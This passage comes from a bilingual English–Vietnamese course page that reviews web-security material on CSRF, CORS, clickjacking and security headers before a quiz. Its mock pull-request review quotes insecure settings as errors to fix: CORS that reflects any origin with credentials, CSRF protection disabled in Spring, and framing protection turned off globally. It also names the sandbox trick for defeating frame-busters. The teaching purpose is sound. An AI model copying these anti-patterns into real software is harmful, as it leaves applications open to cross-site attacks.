<li><strong>5.4 · Security Headers:</strong> Tamper-evident seals and handling labels stamped on the outside of every parcel (HSTS, <code>nosniff</code>, <code>Referrer-Policy</code>, <code>COOP</code>) — cheap to apply, yet useless if a sub-warehouse (an Nginx <code>location</code> block) strips the seals off.</li>
</ul>

<div class="lz-flow">
  <div class="lz-step">
    <span class="lz-k">5.1 · CSRF</span>
    <span class="lz-t">Stop forged actions</span>
    <span class="lz-d">Never mutate state on <code>GET</code>; enforce strict <code>Content-Type: application/json</code>; pair explicit <code>SameSite=Lax</code> + <code>__Host-</code> cookies with <code>Sec-Fetch-Site</code>/<code>Origin</code> and constant-time CSRF tokens (keep Spring <code>CsrfFilter</code> on for cookie apps).</span>
  </div>
  <div class="lz-step">
    <span class="lz-k">5.2 · CORS</span>
    <span class="lz-t">Control cross-origin reads</span>
    <span class="lz-d">Never reflect arbitrary <code>Origin</code> or trust <code>Origin: null</code>; match exact normalized origins via <code>Set.has()</code>; always send <code>Vary: Origin</code>; remember simple requests execute server writes before CORS hides the response.</span>
  </div>
  <div class="lz-step">
    <span class="lz-k">5.3 · Clickjacking</span>
    <span class="lz-t">Block invisible frames</span>
    <span class="lz-d">Drop JS frame-busters and obsolete <code>ALLOW-FROM</code>; send HTTP <code>CSP: frame-ancestors 'none'</code> + <code>X-Frame-Options: DENY</code> globally, isolate read-only partner widgets on dedicated routes, and layer <code>SameSite</code> + <code>Sec-Fetch-Dest</code>.</span>
  </div>
  <div class="lz-step">
    <span class="lz-k">5.4 · Headers</span>
    <span class="lz-t">Seal every response</span>
    <span class="lz-d">Stage HSTS safely (never on dev <code>localhost</code>), send <code>nosniff</code> + <code>Referrer-Policy</code> + <code>X-XSS-Protection: 0</code> + OAuth-safe <code>COOP</code> + <code>Cache-Control: no-store</code>, use Nginx snippets with <code>always</code>, and verify via <code>curl -sI</code>.</span>
  </div>
</div>

<p>When reviewing any web frontend + API + Nginx stack (in your capstone project or during OJT), verify that all four Chapter 5 browser-security layers hold together without fighting each other:</p>

<div class="lz-stack">
  <div class="lz-layer">
    <span class="lz-k">Layer 1 · Transport &amp; baseline response seals (5.4)</span>
    <span class="lz-v">Staged HSTS on production HTTPS only, <code>X-Content-Type-Options: nosniff</code> (paired with safe upload <code>Content-Type</code>), <code>Referrer-Policy: strict-origin-when-cross-origin</code> (<code>no-referrer</code> on token/admin pages), <code>X-XSS-Protection: 0</code>, <code>COOP</code>/<code>CORP</code>, <code>Cache-Control: no-store</code> on private APIs, no <code>X-Powered-By</code>/version banners, and Nginx snippet + <code>always</code> so 404/500 and child <code>location</code> blocks keep their headers.</span>
  </div>
  <div class="lz-layer">
    <span class="lz-k">Layer 2 · UI framing &amp; interaction integrity (5.3)</span>
    <span class="lz-v">HTTP <code>Content-Security-Policy: frame-ancestors 'none'</code> + <code>X-Frame-Options: DENY</code> on sensitive pages (explicit partner allowlist only on isolated read-only widget routes), backed by <code>Sec-Fetch-Dest</code> checks and step-up re-authentication for destructive actions (also mitigating Double-Clickjacking).</span>
  </div>
  <div class="lz-layer">
    <span class="lz-k">Layer 3 · Cross-origin read boundary (5.2)</span>
    <span class="lz-v">Exact normalized <code>Origin</code> allowlist (<code>Set.has()</code>) with <code>Vary: Origin</code>, zero wildcard/pattern reflection with credentials, strict rejection of <code>Origin: null</code>, public <code>*</code> separated from authenticated endpoints, and single-owner CORS (backend OR Nginx, verified with preflight <code>OPTIONS</code> tests).</span>
  </div>
  <div class="lz-layer">
    <span class="lz-k">Layer 4 · Cross-site state-change barrier (5.1)</span>
    <span class="lz-v">No state-changing <code>GET</code> routes, strict <code>Content-Type</code> enforcement (415 on mismatch), explicit <code>SameSite=Lax</code> + <code>__Host-</code> cookies, <code>Sec-Fetch-Site</code>/<code>Origin</code> validation, Synchronizer or HMAC-signed Double-Submit CSRF tokens compared via <code>crypto.timingSafeEqual</code>, and automated <code>node --test</code> + <code>curl</code> checks in CI.</span>
  </div>
</div>

<h3>At work: a real pull-request review</h3>
<p>Picture a release-hardening sprint during your OJT where a teammate submits a pull request titled <em>"Enable CORS for Next.js frontend, allow partner iframe embed, and add Nginx security headers"</em> on an Express + Nginx + Spring Boot 3 stack. Everything looks green in manual browser clicks, yet a senior engineer blocks the merge with four crisp Chapter 5 review comments:</p>
<ul>
<li><strong>CSRF &amp; Spring Security shortcut (5.1):</strong> <em>"Your Express handler parses <code>text/plain</code> bodies as JSON without checking <code>Content-Type</code>, assumes <code>SameSite=Lax</code> covers everything (forgetting our legacy <code>promo.company.vn</code> subdomain and Firefox/Safari when <code>SameSite</code> is omitted), and the Spring Boot service still has <code>.csrf(csrf -&gt; csrf.disable())</code> even though it reads an <code>HttpOnly</code> refresh cookie! Enforce <code>application/json</code>, keep explicit <code>SameSite=Lax</code> + <code>Sec-Fetch-Site</code> + CSRF tokens, and re-enable Spring <code>CsrfFilter</code> with <code>SpaCsrfTokenRequestHandler</code> + <code>CsrfCookieFilter</code>."</em></li>
<li><strong>CORS reflection &amp; missing Vary (5.2):</strong> <em>"When the browser rejected <code>*</code> with cookies, you switched Express to <code>cors({ origin: true, credentials: true })</code> and Spring to <code>setAllowedOriginPatterns(List.of("*"))</code> — both silently reflect EVERY attacker Origin with credentials! Replace them with an exact allowlist <code>Set</code>, add <code>Vary: Origin</code>, reject <code>Origin: null</code>, and remove the duplicate CORS headers from Nginx so only one layer owns them."</em></li>
<li><strong>Clickjacking &amp; framing headers (5.3):</strong> <em>"Putting <code>frame-ancestors 'none'</code> inside a Next.js <code>&lt;meta http-equiv&gt;</code> tag does nothing, and adding <code>Content-Security-Policy: default-src 'self'</code> does NOT block framing because <code>frame-ancestors</code> never inherits <code>default-src</code>. Also, disabling <code>frameOptions().disable()</code> globally in Spring Boot to support one partner widget exposes our whole admin panel — split the embed onto a dedicated read-only route using a second <code>@Order(1)</code> <code>SecurityFilterChain</code> with an explicit <code>frame-ancestors</code> allowlist."</em></li>
<li><strong>Security headers &amp; Nginx traps (5.4):</strong> <em>"Never jump straight to <code>max-age=31536000; includeSubDomains; preload</code> before auditing old subdomains, drop <code>X-XSS-Protection: 1; mode=block</code> for <code>0</code>, switch <code>COOP</code> to <code>same-origin-allow-popups</code> so Google OAuth popups keep working, and check <code>curl -sI</code> on <code>/static/</code> and <code>/404</code>: your new <code>location /static/ { add_header Cache-Control ...; }</code> wiped out every parent Nginx security header, and omitting <code>always</code> left 404/500 responses completely unarmored!"</em></li>
</ul>

<h3>What interviewers will ask</h3>
<p>These three Chapter 5 questions show up constantly in OJT and junior backend interviews — lead with the crisp one-sentence verdict, then name the exact browser mechanism:</p>
<ul>
<li><strong>"If our backend enforces a strict CORS allowlist AND sets <code>SameSite=Lax</code> on session cookies, can we safely remove CSRF tokens?"</strong> — No: CORS only controls whether cross-origin JavaScript can READ the response — simple cross-origin requests (like form <code>POST</code> or <code>text/plain</code>) skip <code>OPTIONS</code> preflight and execute server writes before CORS hides the reply. Meanwhile, explicit <code>SameSite=Lax</code> closes Chrome's 2-minute <code>Lax+POST</code> window (which only affects cookies that omit <code>SameSite</code>), yet still leaves four real blind spots: cross-site top-level <code>GET</code> navigations, a compromised sibling subdomain (same-site, bypassing even <code>SameSite=Strict</code>), <code>SameSite=None</code> flows, and legacy WebViews. Keep layered CSRF protection on every cookie-authenticated state change.</li>
<li><strong>"We already require a Synchronizer CSRF token on every <code>POST</code> form — why can Clickjacking still succeed, and why should we send <code>CSP: frame-ancestors</code> alongside <code>X-Frame-Options</code>?"</strong> — In Clickjacking, the victim clicks a real button on your own page loaded inside a transparent <code>&lt;iframe&gt;</code>, so your own page submits a valid CSRF token automatically (and JS frame-busters are trivially neutralized by <code>&lt;iframe sandbox="allow-forms"&gt;</code>). Send HTTP <code>CSP: frame-ancestors 'none'</code> paired with <code>X-Frame-Options: DENY</code>: modern browsers obey <code>frame-ancestors</code> (which supports multiple partner origins, validates the whole nested ancestor chain, and supports <code>Report-Only</code>) while legacy browsers fall back to <code>X-Frame-Options</code> — remembering <code>frame-ancestors</code> never inherits <code>default-src</code> and is ignored in <code>&lt;meta&gt;</code> tags.</li>
<li><strong>"Nginx already redirects all HTTP traffic to HTTPS with 301, and we send <code>X-Content-Type-Options: nosniff</code> — what is still missing against SSL stripping, upload XSS, and Nginx header regressions?"</strong> — A 301 redirect only happens AFTER the browser already sends the first plaintext HTTP request (open to SSL stripping on public Wi-Fi), so you need staged HSTS (starting at <code>max-age=300</code>, verifying subdomains before <code>includeSubDomains</code>, and only enabling on production HTTPS); <code>nosniff</code> stops MIME sniffing and blocks non-JS responses in <code>&lt;script&gt;</code> tags, NOT files the server itself labels <code>text/html</code> or <code>image/svg+xml</code> (which must be downgraded to <code>application/octet-stream</code> + <code>Content-Disposition: attachment</code>); and in Nginx, always include a shared security-headers snippet with the <code>always</code> keyword inside any <code>location</code> block that defines its own <code>add_header</code>, verified via <code>curl -sI</code> on both 200 and 404 paths.</li>
</ul>

<div class="pitfall co-tieu-de">
  <p><strong>Trap — confusing WHICH threat each browser boundary actually stops.</strong> Most missed questions in this quiz — and most real-world Chapter 5 misconfigurations — stem from four boundary mix-ups: treating CORS errors or <code>SameSite=Lax</code> as a complete shield against CSRF writes; "fixing" browser CORS errors by reflecting every <code>Origin</code> (<code>origin: true</code> / <code>allowedOriginPatterns("*")</code>) or trusting <code>Origin: null</code>; trusting CSRF tokens, JS frame-busters, <code>default-src 'self'</code>, or <code>&lt;meta&gt;</code> tags to block Clickjacking; and deploying security headers blindly (instant HSTS <code>preload</code>, deprecated <code>X-XSS-Protection: 1; mode=block</code>, OAuth-breaking <code>COOP: same-origin</code>, or Nginx <code>location</code> blocks silently wiping parent <code>add_header</code> rules without <code>always</code>). Match every browser defense to its exact job, then lock it down with automated tests and <code>curl</code>.</p>
</div>

<h3>How to use your score</h3>
<p>Every missed question maps straight to a Chapter 5 lesson and the real-world milestone behind it — re-run that lesson's Node.js demo before moving on to Chapter 6:</p>
<table>
  <thead>
    <tr>
      <th>Real-world milestone</th>
      <th>Key lesson</th>
      <th>Quiz &amp; review</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td>Netflix (10/2006), Gmail filter (2007), YouTube CSRF (2008) &amp; <code>Origin</code> header proposal (2008)</td>
      <td>Browsers auto-attach cookies cross-site; pair explicit <code>SameSite=Lax</code> with <code>Sec-Fetch-Site</code>/<code>Origin</code> and CSRF tokens.</td>
      <td>Q1–2 · <a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">Lesson 5.1</a></td>
    </tr>
    <tr>
      <td>PortSwigger CORS research (2016) &amp; Chen et al. (NDSS 2018)</td>
      <td>Never reflect arbitrary <code>Origin</code> or trust <code>null</code>; simple requests still change server state before CORS hides the reply.</td>
      <td>Q3–4 · <a href="/courses/web-security/learn?lessonSlug=sec-5-2-cors">Lesson 5.2</a></td>
    </tr>
    <tr>
      <td>Adobe Flash <code>CVE-2008-4503</code> (2008), Twitter "Don't Click" (02/2009), Facebook Likejacking (2010) &amp; Double-Clickjacking (late 2024)</td>
      <td>Block invisible frames with HTTP <code>CSP: frame-ancestors</code> + <code>X-Frame-Options</code> (not JS/CSRF/<code>&lt;meta&gt;</code>), and add step-up confirmation against <code>window.open</code> tricks.</td>
      <td>Q5–6 · <a href="/courses/web-security/learn?lessonSlug=sec-5-3-clickjacking">Lesson 5.3</a></td>
    </tr>
    <tr>
      <td>Moxie Marlinspike's <code>sslstrip</code> demo (02/2009) → HSTS (<code>RFC 6797</code>, 11/2012)</td>
      <td>A 301 redirect leaves the first HTTP request exposed; stage HSTS safely and verify Nginx <code>add_header</code>/<code>always</code> with <code>curl</code>.</td>
      <td>Q7–8 · <a href="/courses/web-security/learn?lessonSlug=sec-5-4-header">Lesson 5.4</a></td>
    </tr>
  </tbody>
</table>

<div class="note-ct">
  <p><strong>Three real student-project lessons behind this quiz:</strong></p>
  <ul>
    <li><strong>14/11/2026 (MinIO lab — Q6, Q7):</strong> R2 presigned uploads signed client-supplied HTML/SVG <code>Content-Type</code> into a shared media bucket — fixed by downgrading active uploads to <code>application/octet-stream</code> + <code>Content-Disposition: attachment</code> instead of trusting <code>nosniff</code> alone.</li>
    <li><strong>02/07/2026 (GIF proxy — Q3, Q4):</strong> Moving third-party GIF API calls behind a backend proxy avoided exposing keys and sloppy cross-origin workarounds in the browser.</li>
    <li><strong>15/11/2026 (<code>timingSafeEqual</code> — Q2):</strong> Replacing <code>===</code> with <code>crypto.timingSafeEqual</code> (after checking byte lengths) prevented timing leaks when verifying secret tokens.</li>
  </ul>
</div>

<p><strong>Want deeper infrastructure context?</strong> Explore the companion <a href="/courses/nginx">Nginx</a>, <a href="/courses/networking-for-developers">Networking for Developers</a>, and <a href="/courses/spring-boot">Spring Boot</a> courses.</p>

<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP CSRF Prevention Cheat Sheet</span><span class="lc-sub">Authoritative guide to Synchronizer Tokens, HMAC-signed Double-Submit Cookies, Fetch Metadata (Sec-Fetch-Site), and SameSite boundaries.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/HTTP/CORS" target="_blank" rel="noopener">
  <span class="lc-ico">🌐</span>
  <span class="lc-body"><span class="lc-title">MDN Web Docs — Cross-Origin Resource Sharing (CORS)</span><span class="lc-sub">Exact Fetch rules for Simple Requests vs. OPTIONS Preflight, credentialed requests, wildcard restrictions, and Vary: Origin.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Clickjacking_Defense_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">🖼️</span>
  <span class="lc-body"><span class="lc-title">OWASP Clickjacking Defense Cheat Sheet</span><span class="lc-sub">Reference for CSP frame-ancestors, X-Frame-Options fallback, SameSite cookie support, and why JS frame-busters fail.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/HTTP_Headers_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP HTTP Headers Cheat Sheet</span><span class="lc-sub">Up-to-date production checklist for HSTS, nosniff, Referrer-Policy, Permissions-Policy, COOP/CORP, and deprecated headers to drop.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-5-5-lab">
  <span class="lc-ico">🧪</span>
  <span class="lc-body"><span class="lc-title">Review Lab 5.5 — Chapter 5 Lab &amp; Project Milestone 5</span><span class="lc-sub">Re-run the Chapter 5 break-and-fix lab across CSRF, CORS, framing, and security headers before moving on.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-6-1-ssrf">
  <span class="lc-ico">➡️</span>
  <span class="lc-body"><span class="lc-title">Next up: Chapter 6, Lesson 6.1 — SSRF: when your server fetches for attackers</span><span class="lc-sub">Shift from browser-side guards to server-side risks: see how an attacker turns your own backend into a proxy hitting cloud metadata 169.254.169.254 and internal services.</span></span>
</a>
</div>

<div class="ml-vi">
<span class="eyebrow">Chương 5 · Bài 5.6 · Kiểm tra</span>
<h2>Kiểm tra độ vững Chương 5: CSRF, CORS, Clickjacking và Checklist Header Bảo mật</h2>
<p class="lead">Tám câu hỏi tình huống đọc mã, xử lý sự cố và cấu hình production bám sát toàn bộ Chương 5 (từ Bài 5.1 đến Bài 5.4 và Lab 5.5). Bạn có 20 phút — hãy đọc từng request, từng response header và từng đoạn cấu hình như một lập trình viên backend đang duyệt phát hành trước khi mở cho sinh viên dùng thật.</p>

<div class="callout ok">
<p><strong>Mục tiêu: đạt từ 7/8 câu trở lên.</strong> Đề không hỏi học thuộc tên header — mỗi câu là một tình huống thực tế ở đồ án nhóm (SWP391) hoặc kỳ thực tập (OJT), kiểm tra xem bạn có đặt từng lá chắn trình duyệt — chống CSRF (5.1), CORS (5.2), chống nhúng khung (5.3) và header bảo mật (5.4) — vào đúng mối đe doạ mà nó thật sự chặn được hay không. Nhớ luật đạo đức xuyên suốt khoá: chỉ chạy thử các kịch bản vượt CSRF, CORS, nhúng khung hoặc kiểm header trên ứng dụng thử cục bộ <code>127.0.0.1</code> của chính bạn.</p>
</div>

<h3>Tự kiểm trước khi làm</h3>
<p>Trước khi bấm bắt đầu, hãy tự hỏi 6 câu ngắn sau — câu nào còn lấn cấn, mở lại đúng bài đó xem trước:</p>
<ul>
<li>Tôi có giải thích được vì sao trình duyệt tự gắn cookie liên trang, rủi ro khi bỏ trống <code>SameSite</code> (Firefox/Safari và cửa sổ 2 phút của Chrome), cùng các điểm mù còn lại của <code>SameSite=Lax</code> tường minh không? — xem lại <a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">Bài 5.1</a>.</li>
<li>Tôi có chọn được phòng thủ CSRF đa lớp cho Express/Next.js hoặc Spring Boot 3 mà không cài gói ngừng bảo trì hay tắt nhầm CSRF trên tuyến còn dùng cookie không? — xem lại <a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">Bài 5.1</a>.</li>
<li>Tôi có phân biệt được vì sao phản chiếu <code>Origin</code> tuỳ ý hay tin <code>Origin: null</code> làm thủng CORS có credentials, và vì sao lỗi đỏ CORS trên Console không ngăn được request đơn giản sửa dữ liệu server không? — xem lại <a href="/courses/web-security/learn?lessonSlug=sec-5-2-cors">Bài 5.2</a>.</li>
<li>Tôi có cấu hình được CORS an toàn cho production bằng danh sách trắng nguồn gốc chính xác, header <code>Vary: Origin</code> và để đúng một tầng quản lý không? — xem lại <a href="/courses/web-security/learn?lessonSlug=sec-5-2-cors">Bài 5.2</a>.</li>
<li>Tôi có giải thích được vì sao CSRF token và JS frame-buster không chặn được Clickjacking, đồng thời khoá nhúng khung bằng HTTP <code>CSP: frame-ancestors</code> + <code>X-Frame-Options</code> và tách riêng widget đối tác không? — xem lại <a href="/courses/web-security/learn?lessonSlug=sec-5-3-clickjacking">Bài 5.3</a>.</li>
<li>Tôi có triển khai được HSTS theo giai đoạn an toàn, tránh bẫy của <code>nosniff</code> và popup OAuth, đồng thời dùng <code>curl</code> bắt lỗi mất header bảo mật trên tuyến tĩnh hay 404 của Nginx không? — xem lại <a href="/courses/web-security/learn?lessonSlug=sec-5-4-header">Bài 5.4</a>.</li>
</ul>

<h3>Ôn nhanh mạch Chương 5 trong 30 giây</h3>
<p>Trong <strong>OWASP Top 10:2025</strong>, Chương 5 gắn với hai nhóm rủi ro chính:</p>
<ul>
<li><strong>A02:2025 Security Misconfiguration</strong> (trước là A05:2021): bao trùm các lỗi thiếu hoặc cấu hình cẩu thả ở lớp trình duyệt như phản chiếu CORS tuỳ ý, thiếu <code>frame-ancestors</code>, hay mất header bảo mật trên Nginx.</li>
<li><strong>A01:2025 Broken Access Control</strong> (A01:2021): bao trùm các hành động đổi dữ liệu trái phép và đọc trộm dữ liệu khác nguồn khi thiếu phòng thủ CSRF hoặc mở CORS quá rộng để trang ngoài lợi dụng phiên đăng nhập của nạn nhân.</li>
</ul>
<p><strong>Liên tưởng đời thường:</strong> hãy hình dung Chương 5 như việc hiểu rõ từng chốt bảo vệ có sẵn trong một toà nhà phòng giao dịch thực sự chặn được gì:</p>
<ul>
<li><strong>5.1 · CSRF:</strong> Phòng văn thư tự đóng con dấu chữ ký thật của bạn lên mọi phong bì gửi phòng kế toán — trừ khi bạn đòi thêm phiếu bí mật dùng một lần (CSRF token) và kiểm tra phong bì tới từ hành lang nào (<code>Sec-Fetch-Site</code>/<code>Origin</code>).</li>
<li><strong>5.2 · CORS:</strong> Tấm kính cường lực quanh phòng hồ sơ (SOP) vẫn cho người ngoài nhét tờ đơn qua khe, còn CORS là tờ giấy phép quy định văn phòng đối tác cụ thể nào được phép ĐỌC lại tài liệu qua tấm kính.</li>
<li><strong>5.3 · Clickjacking:</strong> Dù có phiếu bí mật, kẻ gian vẫn có thể dán một tấm kính tàng hình chứa nút "Xác nhận chuyển khoản" thật của bạn đè lên thùng quay thưởng giả — trừ khi bạn cấm người khác lồng giao diện mình vào khung (<code>frame-ancestors 'none'</code>).</li>
<li><strong>5.4 · Security Headers:</strong> Dấu niêm phong và nhãn hướng dẫn an toàn dán ngay ngoài vỏ mọi bưu kiện (HSTS, <code>nosniff</code>, <code>Referrer-Policy</code>, <code>COOP</code>) — chi phí gần như bằng 0, nhưng vô nghĩa nếu kho trung chuyển (một khối <code>location</code> trên Nginx) tự bóc mất nhãn.</li>
</ul>

<div class="lz-flow">
  <div class="lz-step">
    <span class="lz-k">5.1 · CSRF</span>
    <span class="lz-t">Chặn lệnh giả liên trang</span>
    <span class="lz-d">Cấm <code>GET</code> đổi dữ liệu; ép chặt <code>Content-Type: application/json</code>; ghép <code>SameSite=Lax</code> tường minh + cookie <code>__Host-</code> với <code>Sec-Fetch-Site</code>/<code>Origin</code> và token CSRF so bằng <code>timingSafeEqual</code> (giữ <code>CsrfFilter</code> bên Spring nếu còn cookie).</span>
  </div>
  <div class="lz-step">
    <span class="lz-k">5.2 · CORS</span>
    <span class="lz-t">Kiểm soát quyền đọc chéo nguồn</span>
    <span class="lz-d">Không bao giờ phản chiếu <code>Origin</code> tuỳ ý hay tin <code>Origin: null</code>; khớp danh sách trắng chuẩn hoá bằng <code>Set.has()</code>; luôn gửi <code>Vary: Origin</code>; nhớ request đơn giản đổi dữ liệu server trước khi CORS ẩn response.</span>
  </div>
  <div class="lz-step">
    <span class="lz-k">5.3 · Clickjacking</span>
    <span class="lz-t">Khoá khung nhúng tàng hình</span>
    <span class="lz-d">Bỏ JS frame-buster và <code>ALLOW-FROM</code> lỗi thời; gửi HTTP header <code>CSP: frame-ancestors 'none'</code> + <code>X-Frame-Options: DENY</code> mặc định toàn cục, tách widget đối tác sang tuyến chỉ-đọc, và xếp thêm <code>SameSite</code> + <code>Sec-Fetch-Dest</code>.</span>
  </div>
  <div class="lz-step">
    <span class="lz-k">5.4 · Header</span>
    <span class="lz-t">Niêm phong mọi phản hồi</span>
    <span class="lz-d">Bật HSTS theo 4 bước (không bật trên dev <code>localhost</code>), gửi <code>nosniff</code> + <code>Referrer-Policy</code> + <code>X-XSS-Protection: 0</code> + <code>COOP</code> hợp popup OAuth + <code>Cache-Control: no-store</code>, dùng snippet Nginx kèm <code>always</code> và tự kiểm bằng <code>curl -sI</code>.</span>
  </div>
</div>

<p>Khi review bất kỳ hệ thống frontend + API + Nginx nào (trong dự án xuyên suốt hay lúc đi thực tập OJT), hãy kiểm tra cả 4 tầng bảo vệ trình duyệt Chương 5 có đứng vững cùng nhau mà không giẫm chân nhau hay không:</p>

<div class="lz-stack">
  <div class="lz-layer">
    <span class="lz-k">Tầng 1 · Đường truyền &amp; niêm phong phản hồi cơ bản (5.4)</span>
    <span class="lz-v">Bật HSTS theo giai đoạn chỉ trên HTTPS production, <code>X-Content-Type-Options: nosniff</code> (đi cặp <code>Content-Type</code> upload an toàn), <code>Referrer-Policy: strict-origin-when-cross-origin</code> (<code>no-referrer</code> cho trang chứa token/admin), <code>X-XSS-Protection: 0</code>, <code>COOP</code>/<code>CORP</code>, <code>Cache-Control: no-store</code> cho API riêng tư, ẩn <code>X-Powered-By</code>/phiên bản <code>Server</code>, và gom snippet Nginx kèm <code>always</code> để trang 404/500 và khối con <code>location</code> không mất giáp.</span>
  </div>
  <div class="lz-layer">
    <span class="lz-k">Tầng 2 · Toàn vẹn khung giao diện UI (5.3)</span>
    <span class="lz-v">HTTP header <code>Content-Security-Policy: frame-ancestors 'none'</code> + <code>X-Frame-Options: DENY</code> cho trang nhạy cảm (chỉ mở danh sách trắng đối tác trên tuyến widget chỉ-đọc tách biệt), hậu thuẫn bằng kiểm tra <code>Sec-Fetch-Dest</code> và xác thực lại với thao tác huỷ diệt (giảm thiểu luôn Double-Clickjacking).</span>
  </div>
  <div class="lz-layer">
    <span class="lz-k">Tầng 3 · Ranh giới đọc dữ liệu khác nguồn (5.2)</span>
    <span class="lz-v">Danh sách trắng <code>Origin</code> chuẩn hoá khớp chính xác (<code>Set.has()</code>) kèm <code>Vary: Origin</code>, cấm tuyệt đối phản chiếu wildcard/mẫu đi với credentials, từ chối <code>Origin: null</code>, tách tuyến công khai <code>*</code> khỏi tuyến xác thực và chỉ một tầng sở hữu CORS (backend HOẶC Nginx, kèm test preflight <code>OPTIONS</code>).</span>
  </div>
  <div class="lz-layer">
    <span class="lz-k">Tầng 4 · Chốt chặn hành động giả liên trang (5.1)</span>
    <span class="lz-v">Không đổi trạng thái qua <code>GET</code>, kiểm chặt <code>Content-Type</code> (trả 415 khi sai), cookie <code>__Host-</code> + <code>SameSite=Lax</code> tường minh, kiểm <code>Sec-Fetch-Site</code>/<code>Origin</code>, Synchronizer Token hoặc Signed Double-Submit Cookie so bằng <code>crypto.timingSafeEqual</code>, và khoá chặt bằng test hồi quy <code>node --test</code> + <code>curl</code> trong CI.</span>
  </div>
</div>

<h3>Ở công ty: một pha review PR thực tế</h3>
<p>Hình dung một sprint tăng cứng trước ngày ra mắt lúc bạn đi thực tập OJT, khi đồng đội mở pull request mang tên <em>"Mở CORS cho frontend Next.js, cho đối tác nhúng iframe và thêm security headers trên Nginx"</em> trên cụm Express + Nginx + Spring Boot 3. Bấm tay trên trình duyệt đều trơn tru, nhưng kỹ sư senior vẫn chặn gộp mã với đúng 4 góp ý gói gọn Chương 5:</p>
<ul>
<li><strong>CSRF &amp; đường tắt bên Spring Security (5.1):</strong> <em>"Handler Express đang parse thân <code>text/plain</code> thành JSON mà không kiểm <code>Content-Type</code>, tin <code>SameSite=Lax</code> lo hết mọi thứ (quên subdomain cũ <code>promo.company.vn</code> và hành vi Firefox/Safari khi bỏ trống <code>SameSite</code>), còn service Spring Boot vẫn để <code>.csrf(csrf -&gt; csrf.disable())</code> dù đang đọc refresh cookie <code>HttpOnly</code>! Hãy ép <code>application/json</code>, giữ <code>SameSite=Lax</code> tường minh + <code>Sec-Fetch-Site</code> + CSRF token, và bật lại <code>CsrfFilter</code> kèm <code>SpaCsrfTokenRequestHandler</code> + <code>CsrfCookieFilter</code> bên Spring."</em></li>
<li><strong>Phản chiếu CORS &amp; thiếu Vary (5.2):</strong> <em>"Lúc trình duyệt chặn <code>*</code> kèm cookie, bạn đổi Express sang <code>cors({ origin: true, credentials: true })</code> và Spring sang <code>setAllowedOriginPatterns(List.of("*"))</code> — cả hai đều âm thầm phản chiếu MỌI Origin của kẻ xấu kèm credentials! Đổi ngay sang danh sách trắng <code>Set</code> khớp chính xác, thêm <code>Vary: Origin</code>, chặn <code>Origin: null</code> và gỡ bỏ dòng CORS trùng trên Nginx để đúng một tầng quản lý."</em></li>
<li><strong>Clickjacking &amp; header chống khung (5.3):</strong> <em>"Đặt <code>frame-ancestors 'none'</code> vào thẻ <code>&lt;meta http-equiv&gt;</code> của Next.js sẽ bị trình duyệt bỏ qua, còn <code>Content-Security-Policy: default-src 'self'</code> KHÔNG chặn nhúng khung vì <code>frame-ancestors</code> không kế thừa <code>default-src</code>. Ngoài ra, gọi <code>frameOptions().disable()</code> toàn cục bên Spring Boot chỉ để mở một widget đối tác sẽ làm hở cả trang quản trị — hãy tách widget sang tuyến chỉ-đọc bằng chuỗi <code>@Order(1)</code> <code>SecurityFilterChain</code> riêng kèm danh sách trắng <code>frame-ancestors</code>."</em></li>
<li><strong>Header bảo mật &amp; bẫy Nginx (5.4):</strong> <em>"Đừng bật thẳng <code>max-age=31536000; includeSubDomains; preload</code> khi chưa rà hết subdomain cũ, đổi <code>X-XSS-Protection: 1; mode=block</code> sang <code>0</code>, đổi <code>COOP</code> sang <code>same-origin-allow-popups</code> để nút đăng nhập Google dạng popup không bị treo, và chạy thử <code>curl -sI</code> vào <code>/static/</code> với <code>/404</code>: khối <code>location /static/ { add_header Cache-Control ...; }</code> mới thêm vừa xoá sạch toàn bộ header bảo mật kế thừa từ khối cha, còn thiếu từ khoá <code>always</code> làm trang 404/500 mất trắng áo giáp!"</em></li>
</ul>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<p>Ba câu hỏi Chương 5 dưới đây xuất hiện rất đều ở phỏng vấn OJT và backend junior — hãy chốt thẳng câu trả lời lõi trong một câu trước khi gọi tên cơ chế trình duyệt:</p>
<ul>
<li><strong>"Nếu backend đã cấu hình danh sách trắng CORS cực chặt VÀ gắn <code>SameSite=Lax</code> cho cookie phiên, liệu mình có gỡ bỏ CSRF token cho gọn được không?"</strong> — Không: CORS chỉ quyết định JavaScript khác nguồn có được ĐỌC câu trả lời hay không — các request đơn giản (như form <code>POST</code> hay <code>text/plain</code>) bỏ qua bước thăm dò <code>OPTIONS</code> và thực thi thay đổi trên server trước khi CORS giấu phản hồi. Trong khi đó, <code>SameSite=Lax</code> tường minh tuy đóng được cửa sổ 2 phút <code>Lax+POST</code> của Chrome (vốn chỉ áp dụng khi bỏ trống <code>SameSite</code>), nhưng vẫn còn 4 điểm mù: điều hướng <code>GET</code> cấp cao nhất từ trang ngoài, subdomain anh em bị chiếm quyền (cùng site nên vượt cả <code>SameSite=Strict</code>), luồng <code>SameSite=None</code> và WebView cũ. Mọi tuyến đổi trạng thái dùng cookie vẫn bắt buộc giữ phòng thủ CSRF đa lớp.</li>
